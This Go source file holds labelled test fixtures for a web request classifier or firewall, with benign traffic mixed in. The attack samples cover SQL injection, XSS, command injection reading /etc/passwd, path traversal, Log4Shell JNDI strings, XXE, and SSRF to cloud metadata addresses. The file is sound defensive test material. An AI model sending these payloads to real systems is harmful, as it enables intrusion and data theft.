package main

import (
	"net/url"
	"strings"
)

// Fixed classifier fixtures. No target option, script engine, file access,
// template rendering, redirects or outbound requests in the origin.
type sample struct {
	method, path, contentType, body string
	header, value                   string
}

func get(path string) sample                   { return sample{method: "GET", path: path} }
func search(v string) sample                   { return get("/search?q=" + url.QueryEscape(v)) }
func (s sample) with(key, value string) sample { s.header, s.value = key, value; return s }
func post(path, contentType, body string) sample {
	return sample{method: "POST", path: path, contentType: contentType, body: body}
}
func jsonPost(path, body string) sample { return post(path, "application/json", body) }
func form(path, value string) sample {
	return post(path, "application/x-www-form-urlencoded", "content="+url.QueryEscape(value))
}

type group struct {
	name  string
	cases []sample
}

func attacks() []group {
	return []group{
		{"SQLi", []sample{
			search("1 UNION SELECT 1,2"), search("1' OR '1'='1"), search("SLEEP(5)"), search("1; DROP TABLE bench_fixture"),
			jsonPost("/api/search", `{"id":"1 OR 2=2"}`), get("/search?q=1%20OR%202%3D2"), get("/search?q=1%2520OR%25202%253D2"),
			search("UN/**/ION SEL/**/ECT 1"), search("1 AND 1=1"), search("1 UNION ALL SELECT NULL"), search("1' OR 1=1 -- "),
			form("/filter", "1; SELECT 42"), search("SELECT COUNT(*) FROM bench_fixture"), search("1 AND SLEEP(5)"), search("1 OR TRUE"),
			jsonPost("/api/filter", `{"filter":"1 UNION SELECT 42"}`), form("/filter", "1 OR 3=3"),
		}},
		{"XSS", []sample{
			search("<script>alert(1)</script>"), search("<img src=x onerror=alert(1)>"), search("<svg onload=alert(1)>"),
			search("javascript:alert(1)"), form("/comment", "<div onclick=alert(1)>test</div>"),
			search(url.QueryEscape("<script>alert(1)</script>")), search("<script>/* mogate */</script>"),
			jsonPost("/api/comment", `{"bio":"<svg onload=alert(1)>"}`), search("<body onload=alert(1)>"),
			form("/comment", "<img src=x onerror=alert(1)>"), search(`<a href="javascript:alert(1)">test</a>`),
			search("<input onfocus=alert(1)>"), form("/preview", "<script>alert(1)</script>"), search("<div onmouseover=alert(1)>test</div>"),
		}},
		{"RCE / 命令注入", []sample{
			search("; cat /etc/passwd"), search("$(id)"), search("`whoami`"), search("| uname -a"), search("; echo mogate"),
			search("powershell.exe -Command Write-Output mogate"), search("bash -c 'echo mogate'"),
			form("/jobs", "; bash -c 'echo mogate'"), jsonPost("/api/jobs", `{"arg":"powershell -Command Write-Output mogate"}`),
			form("/jobs", "| whoami"), search("&& echo mogate"), jsonPost("/api/jobs", `{"arg":"$(id)"}`),
		}},
		{"LFI / 路径遍历", []sample{
			search("../../../../etc/passwd"), get("/files?name=..%2f..%2fetc%2fpasswd"), get("/files?name=..%252f..%252fetc%252fpasswd"),
			search(`..\..\win.ini`), search("php://filter/resource=bench.txt"), search("../mogate-test.txt"),
			get("/%252e%252e%252fetc/passwd"), form("/files", "../../etc/passwd"), jsonPost("/api/files", `{"name":"../../etc/passwd"}`),
			search("file:///etc/passwd"), search(`C:\Windows\win.ini`),
		}},
		{"CVE 与敏感文件补丁", []sample{
			search("${jndi:ldap://example.invalid/a}"), get("/").with("X-Api-Version", "${jndi:ldap://example.invalid/a}"),
			search("${${lower:j}ndi:ldap://example.invalid/a}"), get("/?class.module.classLoader.resources=x"),
			get("/").with("x-middleware-subrequest", "middleware"), get("/.env"), get("/.git/config"), get("/actuator/env"), get("/phpinfo.php"), get("/setup/setupadministrator.action"),
		}},
		{"扫描器 UA", []sample{
			get("/").with("User-Agent", "sqlmap/1.7"), get("/").with("User-Agent", "Nikto/2.1.6"), get("/").with("User-Agent", "Nuclei"),
			get("/").with("User-Agent", "DirBuster"), get("/").with("User-Agent", "Acunetix"), get("/").with("User-Agent", "Masscan"),
		}},
		{"NoSQLi / SSTI / XXE / SSRF", []sample{
			jsonPost("/api/filter", `{"$ne": ""}`), jsonPost("/api/filter", `{"score":{"$gt":0}}`), search("{{7*7}}"), search("${7*7}"),
			form("/preview", "{{7*7}}"), post("/xml", "application/xml", `<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><test>&xxe;</test>`),
			post("/xml", "application/xml", `<!DOCTYPE test SYSTEM "https://example.invalid/test.dtd"><test/>`),
			search("http://169.254.169.254/latest/meta-data/"), jsonPost("/api/link", `{"url":"http://169.254.169.254/latest/meta-data/"}`), search("http://127.0.0.1/private"),
		}},
	}
}

var strictCases = []sample{get("/api/internal/secret"), get("/api/unlisted"), jsonPost("/api/books/42", "{}"), {method: "DELETE", path: "/api/books/42"}}
var leaks = []struct{ kind, raw, masked string }{
	{"手机", "13812345678", "138****5678"}, {"身份证", "11010519491231002X", "110105********002X"},
	{"Luhn 卡号", "4111111111111111", "4111 **** **** 1111"}, {"AWS 示例键", "AKIA1234567890ABCDEF", "[REDACTED]"},
	{"SQL 与 Go 栈标记", "SQLSTATE[42S02] bench missing\ngoroutine 12 [running]", "[STACK TRACE REDACTED]\n[STACK TRACE REDACTED]"},
}

var editors = []struct {
	preset  string
	request sample
}{
	{"wordpress", form("/wp-admin/post.php", `<p>课程录像</p><iframe src="/video"></iframe>`)},
	{"rich_text_editor", form("/api/editor/preview", `<p>课程录像</p><iframe src="/video"></iframe>`)},
}

func benign() []sample {
	var out []sample
	for _, v := range []string{"如何学习MySQL索引优化", "React组件开发指南", "coffee and tea", "O'Reilly books", "100% cotton", "C++ & Go", "SQL joins for beginners", "select a seat", "订单 #12345", "夏日旅行 🚌", "a+b=c", "50% off", "2026-12-26", "D'Angelo", "rock & roll", "苹果（红色）", "武汉到上海 08:30", "Go context cancellation", "What's new in CSS?", "2 < 3 and 5 > 4"} {
		out = append(out, search(v))
	}
	out = append(out,
		get("/"), get("/blog/2026/hello-world"), get("/api/items?page=2&sort=price&order=desc"), get("/assets/app.min.js?v=20"), get("/api/users/42"),
		jsonPost("/api/users", `{"name":"张三","email":"test@example.invalid"}`),
		sample{method: "PUT", path: "/api/users/42", contentType: "application/json", body: `{"name":"陈小明"}`},
		sample{method: "PATCH", path: "/api/orders/42", contentType: "application/json", body: `{"status":"shipped"}`},
		sample{method: "DELETE", path: "/api/cart/3"},
		jsonPost("/api/orders", `{"items":[{"sku":"A-001","qty":2}],"total":29.95}`),
		jsonPost("/api/addresses", `{"city":"济南","address":"山大南路 27 号"}`),
		jsonPost("/api/docs", "{\"markdown\":\"# Go\\n```go\\nfmt.Println(42)\\n```\"}"),
		jsonPost("/api/links", `{"url":"https://example.invalid/article?id=1&lang=zh"}`),
		get("/redirect?next="+url.QueryEscape("/shop?page=1&tag=tea")),
		jsonPost("/graphql", `{"query":"query Books { books { id title author { name } } }"}`),
		get("/account").with("Cookie", "theme=light; locale=zh_CN; session=demo.abc123"),
		get("/profile").with("Authorization", "Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJiZW5jaCJ9.Zml4dHVyZQ"),
		form("/contact", "你好，报价 88 元 & free delivery"), form("/wp-admin/post.php", "<p>学习 <strong>Go</strong></p>"),
		post("/upload", "multipart/form-data; boundary=bench", "--bench\r\nContent-Disposition: form-data; name=\"file\"; filename=\"note.txt\"\r\nContent-Type: text/plain\r\n\r\nhello\r\n--bench--\r\n"),
		get("/api/feed").with("If-None-Match", `"article-12"`), get("/news").with("Referer", "https://example.invalid/?a=1&b=2"),
	)
	for _, ua := range []string{"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36", "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 Version/17.6 Safari/605.1.15", "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148", "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 Chrome/128.0.0.0 Mobile Safari/537.36"} {
		out = append(out, get("/news").with("User-Agent", ua))
	}
	for _, e := range editors {
		out = append(out, e.request)
	}
	return out
}

func (s sample) describe() string {
	path, body := s.path, s.body
	if unescaped, err := url.QueryUnescape(path); err == nil {
		path = unescaped
	}
	if s.contentType == "application/x-www-form-urlencoded" {
		if unescaped, err := url.QueryUnescape(body); err == nil {
			body = unescaped
		}
	}
	text := s.method + " " + path
	if s.body != "" {
		text += " " + body
	}
	if s.header != "" {
		text += " " + s.header + "=" + s.value
	}
	return strings.Join(strings.Fields(text), " ")
}

const (
	evasionGroup      = "语义防绕过对抗"
	conventionalGroup = "常规业务"
	boundaryGroup     = "正常业务" // Original label recorded by security.
)

func evasions() []sample {
	return []sample{
		search("2 < 3 and 5 > 4 UNION SELECT 1"),
		search("2 < 3 and 1=1 -- "),
		search("1' OR 2 < 3 -- "),
		get("/search?q=1%2520OR%2520TRUE"),
		search("1 OR NOT FALSE"),
		get("/search?q=bash%20-c%20%27id%27"),
		jsonPost("/graphql", `{"query":"query Books { $(id) }"}`),
		jsonPost("/graphql", `{"query":"query Books { books { id } } ; cat /etc/passwd"}`),
		jsonPost("/api/docs", "{\"markdown\":\"# Demo\\n```sh\\n; cat /etc/passwd\\n```\"}"),
		jsonPost("/api/docs", "{\"markdown\":\"# Demo\\n<script>alert(1)</script>\"}"),
		form("/wp-admin/post.php", `<p onclick=alert(1)>学习</p>`),
		form("/wp-admin/post.php", `<p><a href="javascript:alert(1)">link</a></p>`),
		jsonPost("/api/links", `{"url":"http://127.0.0.1/admin"}`),
		jsonPost("/api/links", `{"url":"http://localhost:9443/api"}`),
		jsonPost("/api/links", `{"url":"http://2130706433/secret"}`),
		search("2 < 3 and 5 > 4").with("User-Agent", "sqlmap/1.7"),
	}
}

func conventionalBenign() []sample {
	out := make([]sample, 0, 200)
	for _, path := range []string{
		"/home?lang=zh-CN", "/pricing?currency=CNY", "/about/team", "/help/shipping", "/contact?utm_source=newsletter",
		"/assets/main.94bf83.css", "/static/runtime.js?v=3.8.1", "/images/banner.webp?w=960&quality=85", "/fonts/inter-regular.woff2", "/favicon.ico",
		"/blog?page=3&limit=12", "/blog/2026/spring-reading", "/blog/tags/golang", "/authors/lin-chen", "/feed.xml",
		"/products?category=coffee&sort=price_asc", "/products/ceramic-cup?color=blue", "/collections/summer-sale", "/stores?city=Jinan", "/cart?coupon=SPRING15",
		"/docs/start?lang=en", "/docs/v2/accounts", "/docs/api/pagination", "/guides/import-csv", "/changelog/2.4.1",
		"/api/orders?from=2026-03-01&to=2026-03-31", "/api/books?page=4&limit=25", "/api/events?after=evt_971", "/api/invoices/INV-2026-042.pdf", "/api/countries?locale=en-US",
		"/projects/9a31fa6d-1876-49fb-86da-03ea2bbab927", "/workspace/design/board", "/calendar?month=2026-09", "/members?role=editor", "/notifications?unread=true",
		"/news/local?sort=latest", "/courses/intro-to-design", "/tickets/HD-182", "/account/preferences", "/downloads/guide.pdf?utm_source=docs",
	} {
		out = append(out, get(path))
	}
	for _, q := range []string{
		"Go 并发入门", "如何配置家庭网络", "Python 3.12 教程", "前端性能优化", "数据库索引原理",
		"济南周末亲子游", "北京到青岛高铁", "2026-05-01 放假安排", "上海天气预报", "山东大学 图书馆",
		"无线耳机 300元以内", "纯棉短袖 95%棉", "儿童书包 6-8岁", "咖啡豆 中度烘焙", "手机壳 iPhone 15",
		"王小明", "张老师的公开课", "运费怎么算？", "订单退换货流程", "发票抬头修改",
		"O'Connor", "Anne-Marie Smith", "Johnson & Johnson", "Ben & Jerry's", "mia.chen@example.com",
		"Go 1.24 release notes", "CSS grid layout", "TypeScript generics", "React 19 forms", "C++ vector examples",
		"running shoes size 9", "laptop under $900", "20% discount", "coffee grinder $49.99", "USB-C hub 4K",
		"events 2026-07-12", "New York to Boston", "how to reset my password", "kids' rain jackets", "support+orders@example.org",
	} {
		out = append(out, search(q))
	}

	for _, r := range []struct{ method, path, body string }{
		{"POST", "/api/register", `{"name":"林青","email":"lin@example.org","invite":"BOOK24"}`},
		{"PUT", "/api/profile", `{"displayName":"Amy Chen","locale":"zh-CN"}`},
		{"PATCH", "/api/users/27", `{"bio":"Weekend photographer"}`},
		{"POST", "/api/orders", `{"items":[{"sku":"T42","qty":3}],"shipping":{"method":"express"}}`},
		{"PATCH", "/api/orders/502", `{"note":"周五送达"}`},
		{"POST", "/api/addresses", `{"city":"青岛","street":"香港中路 12 号","label":"公司"}`},
		{"PUT", "/api/addresses/16", `{"city":"Boston","street":"15 Park St","zip":"02108"}`},
		{"DELETE", "/api/addresses/11", ""},
		{"POST", "/api/cart/items", `{"sku":"MUG-8","quantity":1}`},
		{"PATCH", "/api/cart/items/18", `{"quantity":4}`},
		{"DELETE", "/api/cart/items/21", ""},
		{"POST", "/webhooks/payment", `{"event":"payment.completed","data":{"orderId":"A983","amount":12800,"currency":"CNY"}}`},
		{"POST", "/webhooks/shipping", `{"event":"parcel.delivered","tracking":"SF1234567890"}`},
		{"POST", "/api/analytics", `{"event":"page_view","properties":{"page":"pricing","source":"email"}}`},
		{"POST", "/api/events/batch", `{"events":[{"name":"open"},{"name":"scroll","percent":75}]}`},
		{"PUT", "/api/settings", `{"notifications":{"email":true,"days":["Mon","Thu"]},"theme":"auto"}`},
		{"PATCH", "/api/preferences", `{"timezone":"Asia/Taipei","compact":false}`},
		{"POST", "/api/teams", `{"name":"Design & Research","members":[12,31]}`},
		{"PUT", "/api/teams/8/members/12", `{"role":"editor"}`},
		{"DELETE", "/api/teams/8/invites/32", ""},
		{"POST", "/api/tasks", `{"title":"整理会议纪要","due":"2026-10-08"}`},
		{"PATCH", "/api/tasks/82", `{"done":true,"labels":["weekly","review"]}`},
		{"POST", "/api/comments", `{"article":96,"text":"Thanks for the tips!"}`},
		{"PUT", "/api/ratings/65", `{"stars":5,"comment":"包装很好"}`},
		{"DELETE", "/api/bookmarks/39", ""},
		{"POST", "/api/tickets", `{"subject":"Invoice copy","priority":"low"}`},
		{"PATCH", "/api/tickets/83", `{"status":"resolved"}`},
		{"POST", "/api/calendar/events", `{"title":"Design sync","start":"2026-09-03T09:00:00+08:00"}`},
		{"PUT", "/api/reminders/9", `{"minutes":15,"channels":["push","email"]}`},
		{"DELETE", "/api/calendar/events/17", ""},
		{"POST", "/api/subscriptions", `{"plan":"basic","interval":"monthly"}`},
		{"PATCH", "/api/billing/contact", `{"email":"billing@example.com"}`},
		{"POST", "/api/coupons/redeem", `{"code":"HELLO20"}`},
		{"PUT", "/api/wishlist/4", `{"name":"Birthday","public":false}`},
		{"POST", "/api/reservations", `{"date":"2026-11-06","time":"18:30","guests":3}`},
		{"PATCH", "/api/inventory/sku-45", `{"available":120}`},
		{"POST", "/api/surveys/45/responses", `{"answers":[{"id":3,"values":["tea","milk"]}]}`},
		{"PUT", "/api/dashboard/layout", `{"columns":2,"widgets":["sales","orders"]}`},
		{"POST", "/api/playlists", `{"title":"Morning","tracks":[23,55,91]}`},
		{"DELETE", "/api/devices/8", ""},
	} {
		s := sample{method: r.method, path: r.path, body: r.body}
		if r.body != "" {
			s.contentType = "application/json"
		}
		out = append(out, s)
	}

	for _, f := range []struct{ path, key, value string }{
		{"/newsletter", "email", "mei@example.com"}, {"/contact", "message", "请发一份产品目录"}, {"/feedback", "comment", "Easy to use!"},
		{"/account/name", "name", "Sean O'Brien"}, {"/preferences", "language", "zh-CN"}, {"/shipping", "address", "18 King St, Apt 2"},
		{"/checkout", "delivery", "pickup"}, {"/coupon", "code", "SAVE10"}, {"/reviews", "content", "很好用，下次再来"},
		{"/support", "subject", "Returns & refunds"}, {"/orders/23/note", "note", "Leave at reception"}, {"/poll/9", "choice", "green"},
		{"/events/52/rsvp", "attendance", "yes"}, {"/booking", "date", "2026-08-18"}, {"/invite", "email", "team+design@example.org"},
		{"/blog/comment", "content", "感谢分享！"}, {"/profile/bio", "bio", "Tea & books"}, {"/catalog/filter", "category", "Home & Garden"},
		{"/search/books", "title", "The Art of Travel"}, {"/alerts", "city", "济南"}, {"/account/timezone", "zone", "Asia/Shanghai"},
		{"/cart/7", "quantity", "2"}, {"/subscriptions/pause", "weeks", "4"}, {"/help/request", "topic", "Account settings"},
	} {
		out = append(out, post(f.path, "application/x-www-form-urlencoded", url.Values{f.key: {f.value}}.Encode()))
	}
	for _, f := range []struct{ path, name, text string }{
		{"/tickets/5/files", "steps.txt", "Open the app\nTap Settings"}, {"/notes/import", "meeting.txt", "周会记录：下周发布"},
		{"/projects/12/files", "todo.txt", "Review draft\nBook room"}, {"/assignments/8/upload", "answer.txt", "The capital is Paris."},
		{"/orders/14/attachments", "gift.txt", "Happy birthday, Lily!"}, {"/library/upload", "reading.txt", "April reading list\nChapter 3"},
	} {
		out = append(out, post(f.path, "multipart/form-data; boundary=MoGateForm42", "--MoGateForm42\r\nContent-Disposition: form-data; name=\"file\"; filename=\""+f.name+"\"\r\nContent-Type: text/plain\r\n\r\n"+f.text+"\r\n--MoGateForm42--\r\n"))
	}

	for _, h := range []struct{ path, key, value string }{
		{"/shop", "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"},
		{"/photos", "User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15"},
		{"/forum", "User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"},
		{"/dashboard", "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0"},
		{"/mobile/feed", "User-Agent", "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1"},
		{"/deals", "User-Agent", "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36"},
		{"/welcome", "Accept-Language", "zh-CN,zh;q=0.9,en;q=0.8"}, {"/help", "Accept-Language", "en-US,en;q=0.9"},
		{"/guides", "Accept-Language", "zh-TW,zh-Hant;q=0.9"}, {"/pricing", "Accept-Language", "fr-FR,fr;q=0.9,en;q=0.7"},
		{"/signup", "Referer", "https://example.org/pricing?plan=pro&lang=en"}, {"/posts/41", "Referer", "https://www.google.com/"},
		{"/assets/logo.svg", "Referer", "https://example.com/about"}, {"/products/19", "Referer", "https://shop.example.org/search?q=tea&page=2"},
		{"/account/orders", "Cookie", "session=8ea93fbd02ca; locale=zh_CN"}, {"/reader", "Cookie", "fontSize=16; theme=dark"},
		{"/basket", "Cookie", "cartId=ca_8zq34; currency=USD"}, {"/settings", "Cookie", "consent=essential; timezone=Asia%2FTaipei"},
		{"/overview", "Cookie", "_ga=GA1.1.123456789.1720123456; sidebar=collapsed"},
		{"/api/me", "Authorization", "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"},
		{"/api/me/teams", "Authorization", "Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhbGljZSJ9.mX7JkZ5pQce4vD2Rw8j9nVgN7XxLJf8uF0GmB5tYJ3A"},
		{"/api/me/files", "Authorization", "Bearer demo_aW5ib3gtcmVhZC1vbmx5"},
		{"/assets/site.css", "If-None-Match", `"a4e17da3"`}, {"/api/catalog", "If-None-Match", `W/"catalog-74"`},
		{"/avatar/29.png", "If-None-Match", `"982a-517c"`}, {"/articles/81", "If-None-Match", `W/"post-81-v4"`},
		{"/api/messages", "X-Request-ID", "17e50e40-332a-4c32-aac8-f5d89497ab66"}, {"/api/alerts", "X-Request-ID", "313718a44239438eae7a781bfcdf1453"},
		{"/api/reports", "X-Request-ID", "req_01JH4T80NPGZENQ2S09BS6DXMQ"}, {"/api/usage", "X-Request-ID", "2ce62c23-9e8e-494f-b516-73407fe07f6a"},
	} {
		out = append(out, get(h.path).with(h.key, h.value))
	}

	return append(out,
		jsonPost("/graphql", `{"query":"query Viewer { viewer { id name } }"}`),
		jsonPost("/graphql", `{"query":"query Feed { posts(first: 10) { title slug } }"}`),
		jsonPost("/graphql", `{"query":"query Team($id: ID!) { team(id: $id) { name } }","variables":{"id":"42"}}`),
		jsonPost("/graphql", `{"query":"{ categories { id label } }"}`),
		jsonPost("/graphql", `{"query":"query Inbox { notifications { id read } }"}`),
		jsonPost("/api/links", `{"url":"https://go.dev/doc/","title":"Go docs"}`),
		jsonPost("/api/bookmarks", `{"url":"https://developer.mozilla.org/en-US/docs/Web/CSS"}`),
		jsonPost("/api/profile/social", `{"website":"https://example.org/portfolio"}`),
		jsonPost("/api/resources", `{"url":"https://www.w3.org/TR/WCAG22/#intro"}`),
		jsonPost("/api/links", `{"url":"https://example.com/blog?tag=design&lang=en"}`),
		jsonPost("/api/docs", `{"markdown":"# 新手指南\n欢迎加入团队。"}`),
		jsonPost("/api/docs", `{"markdown":"## Checklist\n- Review\n- Publish"}`),
		jsonPost("/api/posts", `{"title":"周末游记","tags":["摄影","旅行"],"draft":true}`),
		jsonPost("/api/notes", `{"text":"Please review **section 2** by Friday."}`),
		jsonPost("/api/pages", `{"slug":"faq","body":"[Help center](/help)"}`),
		jsonPost("/api/reports/export", `{"format":"csv","columns":["date","revenue"]}`),
		jsonPost("/api/share", `{"documentId":17,"access":"comment"}`),
		jsonPost("/api/workspaces", `{"name":"Product Studio","region":"asia"}`),
		jsonPost("/api/boards/2/cards", `{"title":"Update onboarding","position":3}`),
		jsonPost("/api/drafts", `{"title":"Release notes","blocks":[{"type":"paragraph","text":"New calendar view"}]}`),
	)
}
